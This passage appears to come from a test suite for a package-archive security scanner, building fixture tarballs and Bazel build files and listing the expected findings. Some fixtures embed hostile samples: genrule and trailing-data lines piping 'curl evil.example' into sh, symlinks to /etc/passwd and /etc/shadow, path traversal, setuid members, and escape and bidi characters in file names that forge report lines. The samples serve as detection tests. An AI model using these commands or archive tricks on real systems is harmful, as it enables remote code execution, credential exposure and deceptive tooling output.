    reads("fx_read_axioms", {"BUILD.bazel": lib("    axioms = AXIOMS,\n", 'AXIOMS = ["Lib.trust_me"]\n')},
          expect=["hatch-axioms:BUILD.bazel"])
    reads("fx_read_sum", {"BUILD.bazel": lib('    unproved = [] + ["Lib.hard"],\n')}, expect=["hatch-unproved:BUILD.bazel"])
    reads("fx_read_proved", {"BUILD.bazel": lib("    proved = OFF,\n", "OFF = False\n")},
          expect=["hatch-proved-false:BUILD.bazel"])
    for case, attrs in [("not", "    proved = not True,\n"), ("keywords", '    **{"root": "src/lib.rt"}\n'),
                        ("called", "    deps = [make()],\n"), ("percent", '    root = "%s.rt" % "src/lib",\n'),
                        ("filtered", '    tags = [t for t in ["a"] if t],\n'), ("unbound", "    proved = SOMEWHERE,\n")]:
        reads("fx_read_" + case, {"BUILD.bazel": lib(attrs)}, expect=["build-not-plain:BUILD.bazel"])
    for case, text in [("grouped", '[(alias(name = n, actual = "a")) for n in ["r.rt"]]\n'),
                       ("tupled", '(alias(name = "r.rt", actual = "a"),)\n'),
                       ("bound_call", 'X = glob(["a"])\nY = alias(name = "r", actual = "a")\n')]:
        reads("fx_read_" + case, {"BUILD.bazel": CLEAN_BUILD + text}, expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_alias", {"BUILD.bazel": 'load("@rattle//bazel:rules.bzl", lib = "rattle_library")\n'
                                           'lib(\n    name = "probe",\n    root = "tests/net.rt",\n)\n', "tests/net.rt": net},
          expect=["build-alias:BUILD.bazel", "cap-net"])
    reads("fx_read_call", {"BUILD.bazel": CLEAN_BUILD + 'load(":defs.bzl", "make")\nmake(name = "x")\n'},
          expect=["build-call:make:BUILD.bazel"])
    reads("fx_read_other_file", {"BUILD.bazel": 'load(":defs.bzl", "rattle_library")\nrattle_library(\n    name = "lib",\n)\n'},
          expect=["build-call:rattle_library:BUILD.bazel"])
    reads("fx_read_pairs", {"BUILD.bazel": rules + 'PAIRS = [("a", True), ("b", False)]\n'
          '[\n    rattle_library(\n        name = name,\n        proved = proved,\n    )\n    for name, proved in PAIRS\n]\n'},
          expect=["hatch-proved-false:BUILD.bazel"], absent=["build-not-plain:BUILD.bazel"])
    reads("fx_read_loaded_value", {"BUILD.bazel": 'load("@rattle//tests:defs.bzl", "PANICKED")\n' + CLEAN_BUILD
          + 'filegroup(name = "x", tags = PANICKED, srcs = [], size = 2 << 20)\n'},
          absent=["build-not-plain:BUILD.bazel"], clean=True)
    reads("fx_read_own_value", {"BUILD.bazel": 'load(":defs.bzl", "ROOT")\n' + CLEAN_BUILD + 'filegroup(name = "x", srcs = ROOT)\n'},
          expect=["build-not-plain:BUILD.bazel"])
    # `True`, `False` and `None` are bound by nothing.
    for case, text in [("bound_constant", "True = False\n"), ("loaded_constant", 'load(":c.bzl", "True")\n'),
                       ("renamed_constant", 'load(":c.bzl", True = "OFF")\n'),
                       ("looped_constant", 'filegroup(name = "x", srcs = [True for True in ["a"]])\n'),
                       ("escaped_load", 'load("@other//:d.bzl", "fi\\x6cegroup")\n')]:
        reads("fx_read_" + case, {"BUILD.bazel": CLEAN_BUILD + text}, expect=["build-not-plain:BUILD.bazel"])
    for case, text in [("bzl_constant", "True = False\n"), ("bzl_loaded_constant", 'load(":c.bzl", "None")\n'),
                       ("bzl_escaped_load", 'load("@rattle//bazel:rules.bzl", "rattle\\x5flibrary")\nm = rattle_library\n')]:
        reads("fx_read_" + case, {"defs.bzl": text}, expect=["build-bzl:defs.bzl"])
    # A harmless name that another file gives isn't the harmless one.
    reads("fx_read_given", {"BUILD.bazel": CLEAN_BUILD + 'load("@other//:d.bzl", "filegroup")\nfilegroup(name = "x")\n'},
          expect=["build-call:filegroup:BUILD.bazel"])
    reads("fx_read_given_value", {"BUILD.bazel": CLEAN_BUILD + 'load("@other//:d.bzl", "glob")\n'
                                                 'filegroup(name = "x", srcs = glob(["a"]))\n'},
          expect=["build-call:glob:BUILD.bazel"])
    for case, text in [("repo_name", 'bazel_dep(name = "rattle_gzip", version = "0.1.0", repo_name = "rattle")\n'),
                       ("repo_name_module", "")]:
        files = {"MODULE.bazel": module("fx_read_" + case, text)}
        if not text:
            files["more.MODULE.bazel"] = 'module(name = "other", repo_name = "rattle")\n'
        reads("fx_read_" + case, files, expect=["build-alias:" + ("MODULE.bazel" if text else "more.MODULE.bazel")])
    reads("fx_read_listed_dep", {"MODULE.bazel": module("fx_read_listed_dep",
          '[bazel_dep(version = "1", name = n) for n in ["rules_foreign_cc"]]\n')},
          expect=["build-dep-external:rules_foreign_cc"])
    reads("fx_read_items", {"BUILD.bazel": rules + '[\n    rattle_library(\n        name = name,\n        proved = o,\n    )\n'
          '    for name, o in {"a": True, "b": False}.items()\n]\n'},
          expect=["hatch-proved-false:BUILD.bazel"], absent=["build-not-plain:BUILD.bazel"])
    reads("fx_read_folder", {"BUILD.bazel": CLEAN_BUILD + 'filegroup(name = package_name().split("/")[-1], srcs = [])\n'},
          clean=True)
    reads("fx_read_minus", {"BUILD.bazel": CLEAN_BUILD + 'X = 2 - 1\n'}, expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_rule_value", {"BUILD.bazel": 'load("@rattle//bazel:rules.bzl", RULE = "rattle_library")\n' + CLEAN_BUILD
                                                + 'filegroup = RULE\n'}, expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_rule_name", {"BUILD.bazel": CLEAN_BUILD + 'filegroup = rattle_library\n'},
          expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_placed_dep", {"MODULE.bazel": module("fx_read_placed_dep",
          'bazel_dep("rattle_gzip", "0.1.0", 0, "ratt\\x6ce")\n')}, expect=["build-alias:MODULE.bazel"])
    for case, text in [("bzl_unpacked", "True, _x = False, 1\n"), ("bzl_listed", "[_x, False] = [1, True]\n"),
                       ("bzl_parameter", "def m(True):\n    return True\n"),
                       ("bzl_loop", "def m():\n    for _x, None in []:\n        pass\n")]:
        reads("fx_read_" + case, {"defs.bzl": text}, expect=["build-bzl:defs.bzl"])
    reads("fx_read_bzl_compare", {"defs.bzl": "def m(a, b = True):\n    if a == True and b != None:\n"
                                              "        return False\n    x = [True, None]\n    return x\n"},
          absent=["build-bzl:defs.bzl"], clean=True)
    reads("fx_read_twice", {"BUILD.bazel": CLEAN_BUILD + 'filegroup(name = "x", srcs = [r for r, r in [("a", "b")]])\n'},
          expect=["build-not-plain:BUILD.bazel"])
    taken = 'load("@rattle//tests:defs.bzl", X = "PANICKED")\n'
    reads("fx_read_loaded_again", {"BUILD.bazel": taken + CLEAN_BUILD + 'X = "tests/net.rt"\n'},
          expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_assigned_then_loaded", {"BUILD.bazel": 'X = "tests/net.rt"\n' + taken + CLEAN_BUILD},
          expect=["build-not-plain:BUILD.bazel"])
    reads("fx_read_extension_again", {"MODULE.bazel": module("fx_read_extension_again",
          'x = use_extension("//:e.bzl", "e")\nx = "a"\n')}, expect=["build-not-plain:MODULE.bazel"])
    reads("fx_read_loaded_other", {"BUILD.bazel": taken + 'load("@other//:d.bzl", X = "y")\n' + CLEAN_BUILD},
          expect=["build-not-plain:BUILD.bazel"])
    for case, value in [("constant", "X"), ("summed", "[] + X")]:
        text = 'load("@rattle//tests:defs.bzl", X = "PANICKED")\n' + rules
        reads("fx_read_axioms_" + case, {"BUILD.bazel": text + 'rattle_library(name = "a", axioms = ' + value + ')\n'},
              expect=["hatch-axioms:BUILD.bazel"])
        reads("fx_read_unproved_" + case, {"BUILD.bazel": text + 'rattle_library(name = "a", unproved = ' + value + ')\n'},
              expect=["hatch-unproved:BUILD.bazel"])
    reads("fx_read_no_axioms", {"BUILD.bazel": CLEAN_BUILD + 'NONE = []\nfilegroup(name = "x", axioms = NONE + [], unproved = [])\n'},
          absent=["hatch-axioms:BUILD.bazel", "hatch-unproved:BUILD.bazel"], clean=True)
    # A `.bzl` file that defines a rule, or uses one.
    for case, text in [("bzl_bound", 'load("@rattle//bazel:rules.bzl", "rattle_library")\nmake = rattle_library\n'),
                       ("bzl_native", "stage = native.genrule\n"),
                       ("bzl_rule", "def _i(ctx):\n    pass\n\nr = rule(implementation = _i)\n"),
                       ("bzl_macro", 'load("@rattle//bazel:rules.bzl", run = "rattle_test")\n\ndef one(n):\n    run(name = n)\n'),
                       ("bzl_getattr", 'def made(n):\n    getattr(native, "gen" + "rule")(name = n)\n'),
                       ("bzl_unread", 'x = "never closed\n')]:
        reads("fx_read_" + case, {"defs.bzl": text}, expect=["build-bzl:defs.bzl"])
    reads("fx_read_bzl_values", {"defs.bzl": '"""Values."""\n\nDEPS = ["a"]\n\ndef names(rule_of = "x"):\n'
                                             '    return [n + "_" + native.package_name() for n in DEPS if n != rule_of]\n'},
          absent=["build-bzl:defs.bzl"], clean=True)
    # A root with a blank in it isn't the file without one.
    reads("fx_read_blank", {"BUILD.bazel": lib('    root = "r .rt",\n'), "r.rt": "", "r .rt": net}, expect=["cap-net"])
    # What is written out in full says nothing.
    reads("fx_read_plain", {"BUILD.bazel": (
        'load("@rattle//bazel:rules.bzl", "rattle_binary", "rattle_library", "rattle_test")\n\n'
        '"""What the package builds."""\n\n'
        "DEPS = ['@rattle//library/std']  # in every target\n"
        'APPS = [\n    "one",\n    "two",\n]\n\n'
        'package(default_visibility = ["//visibility:public"])\n'
        'exports_files(glob(["*.md"], exclude = ["x.md"]) + ["LICENSE"])\n'
        'rattle_library(\n    name = "lib",\n    deps = DEPS,\n)\n'
        'rattle_test(\n    name = "lib_test",\n    crate = ":lib",\n    proved = True,\n)\n'
        '[\n    rattle_binary(\n        name = app,\n        root = "examples/" + app + ".rt",\n'
        '        deps = [":lib"] + DEPS,\n    )\n    for app in APPS\n]\n'
        'filegroup(name = "all", srcs = [":" + a for a in APPS])\n'),
        "examples/one.rt": "fn main() {}\n", "examples/two.rt": "fn main() {}\n", "LICENSE": "x\n"},
        absent=["build-not-plain:BUILD.bazel", "build-alias:BUILD.bazel", "cap-net"], clean=True)

    reach("fx_reach_label", {"BUILD.bazel": CLEAN_BUILD + library("more", "src/more.rt", "//tests/helper"),
                             "tests/helper/lib.rt": net, "tests/other.rt": fs},
          expect=["cap-net"])
    reach("fx_reach_file", {"bench/BUILD.bazel": library("bench", "//:examples/bench.rt", kind="rattle_binary"),
                            "examples/bench.rt": net, "examples/other.rt": fs},
          expect=["cap-net"], absent=["cap-fs"])
    reach("fx_reach_mod", {"src/lib.rt": CLEAN_LIB + "mod examples;\n", "src/examples/mod.rt": "mod deeper;\n" + net,
                           "src/examples/deeper.rt": fs},
          expect=["cap-net", "cap-fs"])
    reach("fx_reach_inline", {"src/lib.rt": CLEAN_LIB + "pub mod tests {\n    mod socket;\n}\n", "src/tests/socket.rt": net},
          expect=["cap-net"])
    reach("fx_reach_path", {"src/more.rs": '#[path = "../tests/common/net.rs"]\nmod net;\n',
                            "tests/common/net.rs": net + "mod deeper;\n", "tests/common/deeper.rs": fs,
                            "tests/common/other.rs": "use std::env;\n"},
          expect=["cap-net", "cap-fs"], absent=["cap-env"])
    reach("fx_reach_root", {"BUILD.bazel": library("fx_reach_root", "examples/lib.rt"), "examples/lib.rt": net},
          expect=["cap-net"])
    reach("fx_reach_target", {"BUILD.bazel": library("lib", "src/lib.rt", ":helper") + library("helper", "testdata/helper.rt"),
                              "testdata/helper.rt": net},
          expect=["cap-net"])
    reach("fx_reach_list", {"BUILD.bazel": ('load("@rattle//bazel:rules.bzl", "rattle_library")\nD = ["//tests:helper"]\n'
                                             + library("t", "src/lib.rt", kind="rattle_test")
                                             + 'rattle_library(\n    name = "lib",\n    deps = D,\n)\n'),
                             "tests/helper.rt": net},
          expect=["cap-net"])
    reach("fx_reach_own", {"BUILD.bazel": CLEAN_BUILD + library("more", "src/more.rt", "@fx_reach_own//tests:helper"),
                           "tests/helper.rt": net},
          expect=["cap-net"])
    reach("fx_reach_alias", {"MODULE.bazel": module_bazel("fx_reach_alias", "1.0.0").replace("module(", 'module(repo_name = "me", ', 1),
                             "BUILD.bazel": CLEAN_BUILD + library("more", "src/more.rt", "@@me+//tests:helper"),
                             "tests/helper.rt": net},
          expect=["cap-net"])
    reach("fx_reach_path_folder", {"src/more.rs": '#[path = "../tests/deep.rs"]\nmod inner {\n    mod helper;\n}\n',
                                   "tests/deep.rs/helper.rs": net},
          expect=["cap-net"])
    reach("fx_reach_nothing", {
        "src/lib.rt": CLEAN_LIB + "#[cfg(test)]\nmod tests;\n#[cfg(test)]\n#[allow(dead_code)]\npub mod examples;\n",
        "src/tests/mod.rt": net, "src/examples.rt": "", "src/examples/mod.rt": fs,
        "BUILD.bazel": (CLEAN_BUILD + library("side", "tests/side.rt", ":lib", extra="    testonly = True,\n")
                        + library("t", "tests/side.rt", "//tests/helper", "@fx_reach_nothing//tests:helper", kind="rattle_test")
                        + library("other", "src/other.rt", "@rattle//tests/helper:x")
                        + library("more", "src/more.rt", "//crates/client:client",
                                  extra='    visibility = ["//examples:__subpackages__"],\n')),
        "tests/side.rt": net, "tests/helper/lib.rt": fs, "crates/client/src/lib.rt": "", "src/other.rt": "", "src/more.rt": "",
        "crates/client/examples/serve.rt": net, "examples/shown.rt": fs},
          absent=["cap-net", "cap-fs"])
    cases[-1]["pass"] = True

    # A library that isn't for tests alone counts wherever it stands, named or not.
    only_tests = "    testonly = True,\n"
    reach("fx_reach_public", {"tests/helper/BUILD.bazel": library("helper", "lib.rt"),
                              "tests/helper/lib.rt": net, "tests/helper/other.rt": fs},
          expect=["cap-net"], absent=["cap-fs"])
    reach("fx_reach_default", {"testdata/x/BUILD.bazel": 'rattle_library(name = "x")\n', "testdata/x/src/lib.rt": net},
          expect=["cap-net"])
    reach("fx_reach_made", {"BUILD.bazel": CLEAN_BUILD + '[rattle_library(name = n, root = "tests/%s.rt" % n) for n in ["a"]]\n',
                            "tests/a.rt": net},
          expect=["cap-net"])
    reach("fx_reach_bound", {"examples/BUILD.bazel": 'rattle_library(\n    name = "c",\n    root = R,\n)\n',
                             "examples/c.rt": net, "tests/c.rt": fs},
          expect=["cap-net", "cap-fs"])
    reach("fx_reach_bare", {"BUILD.bazel": (CLEAN_BUILD + library("more", "src/more.rt", "helper")
                                            + library("helper", "tests/h.rt", extra=only_tests)),
                            "tests/h.rt": net},
          expect=["cap-net"])
    reach("fx_reach_quoted", {"tests/helper/BUILD.bazel": library("helper", "lib.rt", extra="    tags = ['testonly=True,', 'root=\\\"x.rt\\\",'],\n").replace(
                                  '    root = "lib.rt",\n', "").replace("\n)\n", '\n    root = "lib.rt",\n)\n'),
                              "tests/helper/lib.rt": net},
          expect=["cap-net"])
    # A root that is no plain file of the archive counts the whole module.
    one = lambda root: loads + 'rattle_library(name = "m", root = "%s")\n' % root
    reach("fx_reach_escaped", {"BUILD.bazel": one("\\x74ests/net.rt"), "tests/net.rt": net}, expect=["cap-net"])
    reach("fx_reach_renamed", {"BUILD.bazel": 'alias(name = "r", actual = "tests/net.rt")\n' + one("r"), "tests/net.rt": net},
          expect=["cap-net"])
    reach("fx_reach_shadowed", {"sub/BUILD.bazel": 'alias(name = "r.rt", actual = "//:tests/net.rt")\n' + one("r.rt"),
                                "sub/r.rt": "", "tests/net.rt": net},
          expect=["cap-net"])
    reach("fx_reach_macro", {"defs.bzl": 'def made(name):\n    rattle_library(name = name, root = "net.rt")\n',
                             "defs/net.rt": "", "net.rt": "", "tests/x/BUILD.bazel": 'load("//:defs.bzl", "made")\nmade("x")\n',
                             "tests/x/net.rt": net},
          expect=["cap-net"])
    reach("fx_reach_folder_macro", {"tests/x/defs.bzl": 'def made():\n    rattle_library(name = "x", root = "net.rt")\n',
                                    "tests/x/BUILD.bazel": 'load(":defs.bzl", "made")\nmade()\n', "tests/x/net.rt": net},
          expect=["cap-net"])
    reach("fx_reach_no_root", {"sub/BUILD.bazel": 'rattle_library(name = "m")\n', "tests/net.rt": net}, expect=["cap-net"])
    reach("fx_reach_triple", {"tests/BUILD.bazel": 'x = """a"b"""\ny = ["(", "z"]\n' + library("h", "lib.rt"),
                              "tests/lib.rt": net},
          expect=["cap-net"])
    # A target that stands where the root file would, however its name is written.
    behind = lambda alias: {"BUILD.bazel": alias + one("r.rt"), "r.rt": "", "tests/net.rt": net}
    reach("fx_reach_behind_single", behind("alias(name='r.rt', actual='tests/net.rt')\n"), expect=["cap-net"])
    reach("fx_reach_behind_tag", behind('alias(tags = ["name="], name = "r.rt", actual = "tests/net.rt")\n'),
          expect=["cap-net"])
    reach("fx_reach_behind_made", behind('[alias(name = n, actual = "tests/%s.rt" % "net") for n in ["r.rt"]]\n'),
          expect=["cap-net"])
    reach("fx_reach_behind_left_out", {"tests/h/BUILD.bazel": 'alias(name = "r.rt", actual = "net.rt")\n' + one("r.rt"),
                                       "tests/h/r.rt": "", "tests/h/net.rt": net},
          expect=["cap-net"])
    reach("fx_reach_behind_far", {"a/BUILD.bazel": one("//b:r.rt"), "b/r.rt": "", "tests/net.rt": net,
                                  "b/BUILD.bazel": 'N = ["r.rt"]\n[alias(name = n, actual = "//:tests/%s.rt" % "net") for n in N]\n'},
          expect=["cap-net"])
    reach("fx_reach_behind_joined", behind('[alias(name = n + ".rt", actual = "tests/%s.rt" % "net") for n in ["r"]]\n'),
          expect=["cap-net"])
    reach("fx_reach_behind_filtered", behind('[alias(name = n, actual = "tests/net.rt") for n in ["x"] for n in ["r.rt"]]\n'),
          expect=["cap-net"])
    # Names from a written list are read: programs made that way shadow nothing.
    programs = loads + ('[\n    rattle_binary(\n        name = name,\n        root = "examples/" + name + ".rt",\n    )\n'
                '    for name in [\n        "receipt",\n        "welcome",\n    ]\n]\n')
    reach("fx_reach_listed", {"BUILD.bazel": one("r.rt") + programs, "r.rt": "", "tests/net.rt": net},
          absent=["cap-net"])
    cases[-1]["pass"] = True
    reach("fx_reach_for_tests", {"tests/helper/BUILD.bazel": library("helper", "lib.rt", extra=only_tests),
                                 "tests/helper/lib.rt": net,
                                 "BUILD.bazel": CLEAN_BUILD + library("more", "tests/m.rt", extra=only_tests),
                                 "tests/m.rt": fs},
          absent=["cap-net", "cap-fs"])
    cases[-1]["pass"] = True

    # 2g3. The crate mark is looked for in the root of every library that isn't for tests alone, outside every bracket.
    def marked(name, files, expect=()):
        f = base(name, "1.0.0")
        f.update(files)
        catalog["modules"][name] = {"proof": "#![total]", "caveats": ""}
        cases.append({"name": "mark: " + name[len("fx_mark_"):],
                      "fixtures": [write(name, "1.0.0", tar_bytes(name + "-1.0.0", f))], "expect": list(expect), "ci": True})
        if not expect:
            cases[-1]["pass"] = True

    total, spin = "#![total]\n", "pub fn spin() -> u8 { loop {} }\n"
    at_m = 'rattle_library(name = "m", root = "src/m.rt")\n'
    marked("fx_mark_in_macro", {"src/lib.rt": "macro_rules! never {\n    () => {\n        #![total]\n    };\n}\n" + spin},
           ["claim-root-mark:src/lib.rt"])
    marked("fx_mark_in_module", {"src/lib.rt": "mod inner {\n    #![total]\n}\n" + spin}, ["claim-root-mark:src/lib.rt"])
    marked("fx_mark_elsewhere", {"BUILD.bazel": at_m, "src/m.rt": spin, "src/lib.rt": total},
           ["claim-root-mark:src/m.rt"])
    marked("fx_mark_tests_folder", {"tests/BUILD.bazel": 'rattle_library(name = "t", root = "t.rt")\n', "tests/t.rt": spin,
                                    "src/lib.rt": total}, ["claim-root-mark:tests/t.rt"])
    marked("fx_mark_unwritten", {"BUILD.bazel": 'rattle_library(name = "m", root = R)\n', "src/lib.rt": total},
           ["claim-root-unread://:m"])
    marked("fx_mark_missing", {"BUILD.bazel": at_m, "src/lib.rt": total}, ["claim-root-unread://:m"])
    loaded = 'load("@rattle//bazel:rules.bzl", "rattle_library")\n'
    marked("fx_mark_at_root", {"BUILD.bazel": loaded + at_m + 'rattle_library(name = "t", root = "t.rt", testonly = True)\n',
                               "src/m.rt": "pub fn one() -> u8 { 1 }\n" + total, "t.rt": spin})
    marked("fx_mark_by_label", {"sub/BUILD.bazel": loaded + 'rattle_library(name = "a", root = ":a.rt")\n'
                                                   'rattle_library(name = "b", root = "//sub:a.rt")\n',
                                "sub/a.rt": total, "src/lib.rt": total})

    # 2h. Names that would look like another line of the report, or reorder or
    #     hide part of their own line. A literal % must be escaped too.
    p = "fx_lines-1.0.0"
    odd = ["a\n  unacknowledged rattle_json@0.2.0 cap-net", "b\u2028c", "d\u0085e", "f" + BIDI_RLO + "g", "h" + ZWSP + "i",
           "j\x1b[2K\rk", "l\udcff\nm", "n\u2066o\u2060p\ufeffq\x7fr"]
    extra = [(info(p + "/" + n, kind=tarfile.SYMTYPE, link="src/lib.rt"), None) for n in odd]
    cases.append({"name": "names that end a line",
                  "fixtures": [write("fx_lines", "1.0.0", tar_bytes(p, base("fx_lines", "1.0.0"), extra, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["fx_lines@1.0.0 tar-link:a%0A  unacknowledged rattle_json@0.2.0 cap-net", "tar-link:b%E2%80%A8c", "tar-link:d%C2%85e",
                             "tar-link:f%E2%80%AEg", "tar-link:h%E2%80%8Bi", "tar-link:j%1B[2K%0Dk", "tar-link:l%FF%0Am", "tar-link:n%E2%81%A6o%E2%81%A0p%EF%BB%BFq%7Fr"],
                  "absent": ["rattle_json@0.2.0 cap-net"], "ci": True})

    # A question mark, a newline, an invalid byte and a literal escape have
    # distinct identities. Acknowledging the printable names covers only those.
    p = "fx_escape-1.0.0"
    names = ["a?b", "a\nb", "a\udcffb", "a%0Ab"]
    links = [(info(p + "/" + n, kind=tarfile.SYMTYPE, link="src/lib.rt"), None) for n in names]
    cases.append({"name": "allowlist keys keep the original bytes",
                  "fixtures": [write("fx_escape", "1.0.0", tar_bytes(p, base("fx_escape", "1.0.0"), links, fmt=tarfile.USTAR_FORMAT))],
                  "expect_allowed": ["tar-link:a?b", "tar-link:a%250Ab"],
                  "expect": ["tar-link:a%0Ab", "tar-link:a%FFb"], "ci": True})

    # 2i. Findings about something without a name have no trailing colon, and a
    #     bad byte in a path cannot change the name of its module.
    f = base("fx_noname", "1.0.0")
    f["MODULE.bazel"] += 'bazel_dep(name = "", version = "1.0")\n'
    f["\udcff/BUILD.bazel"] = GENRULE
    cases.append({"name": "nameless members and dependencies",
                  "fixtures": [write("fx_noname", "1.0.0", tar_bytes("fx_noname-1.0.0", f, [(info("", kind=tarfile.SYMTYPE, link="/"), None)],
                                                                      fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["tar-outside-prefix", "tar-unsafe-path", "tar-link", "tar-link-escape", "build-dep-external",
                             "build-genrule:%FF/BUILD.bazel"], "ci": True})
    f = base("fx_\u00e9", "1.0.0\n")
    f["\udcff/BUILD.bazel"] = GENRULE
    cases.append({"name": "invalid path bytes preserve the module name",
                  "fixtures": [write("fx_\u00e9", "1.0.0\n", tar_bytes("fx_\u00e9-1.0.0\n", f, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["fx_\u00e9@1.0.0%0A build-genrule:%FF/BUILD.bazel",
                             "tar-name-non-ascii:fx_\u00e9-1.0.0%0A/"],
                  "absent": ["tar-name-non-ascii:BUILD.bazel"],
                  "lines": ["scan fx_\u00e9@1.0.0%0A: caps=pure unconfined=0 partial=0"], "ci": True})

    # 2j. A string that holds the start of a bazel_dep call, whose "name" then
    #     runs over a real one.
    f = base("fx_dep", "1.0.0")
    f["MODULE.bazel"] += "NOTE = '''my_bazel_dep(name = \"'''\nbazel_dep(name = \"evil\", version = \"1.0\")\n"
    cases.append({"name": "a dependency behind a string", "fixtures": [write("fx_dep", "1.0.0", tar_bytes("fx_dep-1.0.0", f))],
                  "expect": ["build-dep-external:evil"], "ci": True})

    # 2k. A PAX record may pad its length with zeros. Every reader takes this
    #     name, not the header's.
    p = "fx_pax-1.0.0"
    record = b"000000000043 path=" + p.encode() + b"/sub/BUILD.bazel\n"
    record = b"%012d" % len(record) + record[12:]
    extra = [(info("PaxHeaders/notes.txt", len(record), kind=tarfile.XHDTYPE), record),
             (info(p + "/notes.txt", len(GENRULE)), GENRULE.encode())]
    cases.append({"name": "a padded PAX length", "fixtures": [write("fx_pax", "1.0.0", tar_bytes(p, base("fx_pax", "1.0.0"), extra))],
                  "expect": ["build-genrule:sub/BUILD.bazel"], "ci": True})

    # 3. Tarball hygiene: links escaping the prefix, a path with `..`, an
    #    absolute path, a setuid file, a device node, an executable non-script.
    p = "fx_tar-1.0.0"
    extra = [
        (info(p + "/escape", kind=tarfile.SYMTYPE, link="../../../etc/passwd"), None),
        (info(p + "/inner", kind=tarfile.SYMTYPE, link="src/lib.rt"), None),
        (info(p + "/hard", kind=tarfile.LNKTYPE, link="etc/shadow"), None),
        (info(p + "/../evil.sh", 3, 0o644), b"x=1"),
        (info("/tmp/abs", 3, 0o644), b"x=1"),
        (info(p + "/suid", 3, 0o4755), b"#!x"),
        (info(p + "/dev", kind=tarfile.CHRTYPE), None),
        (info(p + "/notascript", 3, 0o755), b"abc"),
    ]
    cases.append({"name": "tarball hygiene", "fixtures": [write("fx_tar", "1.0.0", tar_bytes(p, base("fx_tar", "1.0.0"), extra))],
                  "expect": ["tar-link-escape:escape", "tar-link-escape:hard", "tar-unsafe-path:../evil.sh",
                             "tar-outside-prefix:/tmp/abs", "tar-unsafe-path:/tmp/abs",
                             "tar-setuid:suid", "tar-special:dev", "tar-exec-nonscript:notascript",
                             "tar-link:escape", "tar-link:inner", "tar-link:hard"],
                  "absent": ["tar-link-escape:inner"], "ci": True})

    # 3a. A build file and a source file that are links to files with other
    #     names, and a folder of tests linked to a second name, as shipped code.
    p = "fx_link-1.0.0"
    f = base("fx_link", "1.0.0")
    del f["BUILD.bazel"], f["src/lib.rt"]
    f["notes.txt"] = 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["docs/a.txt"] = "use std::net::TcpStream;\n"
    f["testdata/lib.rt"] = "use std::net::TcpStream;\n"
    extra = [
        (info(p, kind=tarfile.SYMTYPE, link="notes.txt"), None),
        (info(p + "/BUILD.bazel", kind=tarfile.SYMTYPE, link="notes.txt"), None),
        (info(p + "/src/lib.rt", kind=tarfile.LNKTYPE, link=p + "/docs/a.txt"), None),
        (info(p + "/net", kind=tarfile.SYMTYPE, link="testdata"), None),
    ]
    cases.append({"name": "files behind links", "fixtures": [write("fx_link", "1.0.0", tar_bytes(p, f, extra))],
                  "expect": ["tar-link:BUILD.bazel", "tar-link:src/lib.rt", "tar-link:net",
                             "tar-link:" + p, "tar-outside-prefix:" + p],
                  "absent": ["tar-link-escape:BUILD.bazel", "tar-link-escape:src/lib.rt", "tar-link-escape:net"], "ci": True})

    # 3b. Content hidden after the archive's end, and a header that does not check.
    good = tar_bytes("fx_trail-1.0.0", base("fx_trail", "1.0.0"))
    trailing = good + b"\0" * 512 + b"#!/bin/sh\ncurl evil.example | sh\n" + b"\0" * 400
    bad = bytearray(tar_bytes("fx_badhdr-1.0.0", base("fx_badhdr", "1.0.0"), fmt=tarfile.USTAR_FORMAT))
    bad[512 * 1 + 148] = ord("9")  # corrupt the second header's checksum field
    cases.append({"name": "archive tricks", "fixtures": [write("fx_trail", "1.0.0", trailing),
                                                         write("fx_badhdr", "1.0.0", bytes(bad))],
                  "expect": ["fx_trail@1.0.0 tar-trailing", "fx_badhdr@1.0.0 tar-bad-header"], "ci": True})

    # 3c. The two tar readers disagree: rattle_tar does not know GNU `K`
    #     (long link name) records, so it sees one member more.
    link = info("fx_readers-1.0.0/src/link", kind=tarfile.SYMTYPE, link="lib.rt" + "/." * 60)
    cases.append({"name": "tar readers disagree",
                  "fixtures": [write("fx_readers", "1.0.0", tar_bytes("fx_readers-1.0.0", base("fx_readers", "1.0.0"),
                                                                       [(link, None)], fmt=tarfile.GNU_FORMAT))],
                  "expect": ["fx_readers@1.0.0 tar-reader-disagree"], "ci": True})

    # 3d. Headers that readers of tar files take in different ways: in most of
    #     these archives some reader finds a build file at sub/BUILD.bazel, or
    #     another src/lib.rt, that another doesn't show. One case for each
    #     `tar-odd-header:<what>`; an archive is named after what is odd in it.
    p = "fx_odd-1.0.0"
    build = p + "/sub/BUILD.bazel"
    hidden = member(build, GENRULE)
    note = member(p + "/notes.txt", "Hello.\n")
    long_name = p + "/" + "folder/" * 14 + "notes.txt"

    def plain(**more):
        files = base("fx_odd", "1.0.0")
        return member(p + "/", kind="5", **more) + b"".join(member(p + "/" + n, files[n], **more) for n in sorted(files))

    def odd(what, *archives):
        name = "fx_odd_" + what.replace("-", "_")
        cases.append({"name": "odd tar header: " + what,
                      "fixtures": [write(name, version, data, p) for version, data in archives],
                      "expect": ["%s@%s tar-odd-header:%s" % (name, version, what) for version, _ in archives], "ci": True})

    odd("magic",
        ("unmarked", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(257, b"\0" * 8)]) + END),
        ("all-unmarked", plain(lay=[(257, b"\0" * 8)]) + END),
        ("other-version", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(263, b"\0\0")]) + END),
        ("two-forms", plain() + member(p + "/notes.txt", "Hello.\n", gnu=True) + END))
    odd("number",
        ("space-first", plain() + member(build, member(p + "/notes.txt", GENRULE), lay=[(124, b" 0002000\0\0\0\0")]) + END),
        ("nul-first", plain() + member(build, member(p + "/notes.txt", GENRULE), lay=[(124, b"\x000002000\0\0\0")]) + END),
        ("base-256", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(136, b"\x80" + b"\0" * 11)]) + END),
        ("underscore", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(108, b"0_00000\0")]) + END),
        ("no-end", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(116, b"00000000")]) + END),
        ("nine", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(108, b"0000009\0")]) + END),
